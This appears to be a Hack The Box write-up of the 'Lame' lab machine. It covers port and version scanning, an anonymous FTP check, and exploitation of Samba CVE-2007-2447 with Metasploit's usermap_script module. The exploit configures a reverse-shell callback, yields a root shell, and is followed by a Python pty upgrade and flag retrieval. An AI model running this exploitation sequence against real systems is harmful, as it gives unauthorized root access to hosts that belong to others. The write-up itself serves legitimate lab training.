# Lame - Hack The Box

## 1. Initial Enumeration

I wanted to keep the reconnaissance and exploitation workflow organized inside Metasploit, so I first initialized its database and launched the console:

```bash
sudo msfdb init
sudo msfconsole
```

Once Metasploit started, I created a dedicated workspace for Lame. This keeps the host and scan results associated with this machine rather than mixing them with other assessments.

```text
workspace -a lame
```

I verified that the database connection was active and then used `db_nmap` to scan all TCP ports. The `--min-rate 5000` option asks Nmap to send probes at a relatively high minimum rate, speeding up the initial port sweep.

```text
db_status
db_nmap <TARGET_IP> -p- --min-rate 5000
```

The database was connected through PostgreSQL, and the scan identified five open TCP ports:

```text
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3632/tcp open  distccd
```

At this stage, the open ports suggested several possible avenues:

- **21/tcp - FTP:** worth checking for anonymous access and exposed files.
- **22/tcp - SSH:** potentially useful if credentials could be recovered elsewhere.
- **139/tcp and 445/tcp - SMB:** worth investigating for accessible shares and legacy Samba vulnerabilities.
- **3632/tcp - distccd:** an additional service to keep in mind during enumeration.

The port scan identifies where services are listening, but it does not yet tell us which service provides a viable entry point. I therefore followed up with service-version detection and the default NSE scripts on the discovered ports.

## 2. Service and Version Detection

I ran a targeted scan against the five open ports:

```text
db_nmap <TARGET_IP> -p21,22,139,445,3632 -sV -sC
```
![NMAP Enumeration](Images/Image1.png)

The relevant results were:

```text
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian
3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
```

The scan also reported that anonymous FTP login was allowed:

```text
ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

For SMB, the host scripts identified the workgroup as `WORKGROUP`, the computer name as `lame`, and reported that message signing was disabled.

Two version strings immediately stood out:

```text
vsftpd 2.3.4
Samba 3.0.20-Debian
```

Both versions are associated with well-known historical vulnerabilities, so they were natural candidates for further investigation.

## 3. Checking the FTP Service

The FTP service was running `vsftpd 2.3.4`. This version is widely associated with a backdoor in a compromised distribution of the software.

However, the version banner by itself does not prove that the backdoor is present. The backdoor was associated with a specific compromised release, so a server reporting the same version is not automatically exploitable.

I investigated this lead, but it did not provide a working route into this target. Rather than spending more time relying on the version string alone.

The scan did confirm that anonymous FTP authentication was accepted, so I tested it manually rather than relying only on the NSE result:

```bash
ftp anonymous@<TARGET_IP>
```

The server accepted the login:

```text
Connected to 10.129.1.95.
220 (vsFTPd 2.3.4)
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
```

Once connected, I checked the directory listing and the current working directory:

```text
ftp> ls
229 Entering Extended Passive Mode (|||46726|).
150 Here comes the directory listing.
226 Directory send OK.
ftp> pwd
Remote directory: /
```

Anonymous authentication worked, but the listing returned no visible files and the session showed only the root directory. I therefore had no useful files or credentials to recover through this access, making anonymous FTP a dead end for this machine. It was still useful to verify the finding: anonymous access was genuinely enabled, but it did not expose anything that advanced the attack.
I moved on to the Samba service, which presented another promising vulnerability candidate.


## 4. Identifying the Samba Vulnerability

The SMB service on port 445 identified itself as:

```text
Samba 3.0.20-Debian
```

Researching this version led me to **CVE-2007-2447**, a command-injection vulnerability in Samba's username-mapping functionality. Under vulnerable configurations, specially crafted input can cause commands to be executed by the server.

Metasploit includes a module for this issue. I searched the framework for the relevant Samba exploit:

```text
search samba 3.0.20
```

The search results included:

```text
exploit/multi/samba/usermap_script
```

This matched the Samba username-map vulnerability, so I selected the module:

```text
use exploit/multi/samba/usermap_script
```

Before running an exploit, it is important to inspect its options and understand which values need to be configured.

```text
show options
```
![Metasploit module options](Images/Image2.png)

For this target, I configured the remote host and the local callback interface:

```text
set RHOSTS <TARGET_IP>
set LHOST tun0
```

`RHOSTS` identifies the target machine. `LHOST` tells the reverse connection which local interface to use. In this lab, `tun0` is the VPN interface used to reach the Hack The Box network.

With those values configured, I launched the module:

```text
run
```

Metasploit successfully established a shell on the target.

## 5. Confirming Access and Privileges

After receiving the shell, I immediately checked the identity of the current user:

```bash
whoami
```

The output was:

```text
root
```

This confirmed that the exploit had provided a shell with root privileges. The machine was therefore already fully compromised; there was no need to perform a separate local privilege-escalation step.

This is an important distinction in the attack chain: the Samba vulnerability did not merely provide access as an unprivileged account. In this environment, the resulting command execution gave us a root shell directly.

## 6. Improving Shell Interaction

Although the shell was functional, I wanted a more convenient interactive terminal for the remaining enumeration.

I first checked whether Python was installed:

```bash
which python
python --version
```

The target returned:

```text
/usr/bin/python
Python 2.5.2
```

With Python available, I used its `pty` module to spawn a Bash pseudo-terminal:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

This provides a more usable shell interface for basic interactive work. It does not change the privileges of the session; we were already operating as `root`.

## 7. Locating and Reading the Flags

With root access confirmed, I searched the filesystem for the standard HTB flag filenames:

```bash
find / -type f -name user.txt 2>/dev/null
find / -type f -name root.txt 2>/dev/null
```

The results identified the following paths:

```text
/home/makis/user.txt
/root/root.txt
```

I then read the files:

```bash
cat /home/makis/user.txt
cat /root/root.txt
```
![User and Root flags](Images/Image3.png)

Both flags were successfully retrieved.

---

## Attack Path Summary

1. Initialized Metasploit and created a dedicated `lame` workspace.
2. Scanned all TCP ports and identified FTP, SSH, SMB, and `distccd`.
3. Enumerated service versions and found `vsftpd 2.3.4` and Samba `3.0.20-Debian`.
4. Investigated the FTP version-based lead, but it did not provide a working entry point.
5. Identified Samba CVE-2007-2447 and selected Metasploit's `exploit/multi/samba/usermap_script` module.
6. Configured `RHOSTS` and `LHOST`, then successfully obtained a shell.
7. Verified that the shell was running as `root`.
8. Used the existing root access to locate and read both flags.

## Key Takeaways

- **Enumerate before choosing an exploit.** The initial port scan gave several possible directions; service detection helped narrow them down.
- **Treat version banners as leads, not proof.** A reported software version can suggest a vulnerability, but it does not establish that the target is exploitable. The `vsftpd 2.3.4` result is a good example.
- **Prioritize evidence-backed attack paths.** The Samba version provided a concrete lead to investigate, and the corresponding Metasploit module succeeded.
- **Check the privilege level immediately after gaining access.** The `whoami` result showed that the initial shell was already root, so a separate privilege-escalation phase was unnecessary.
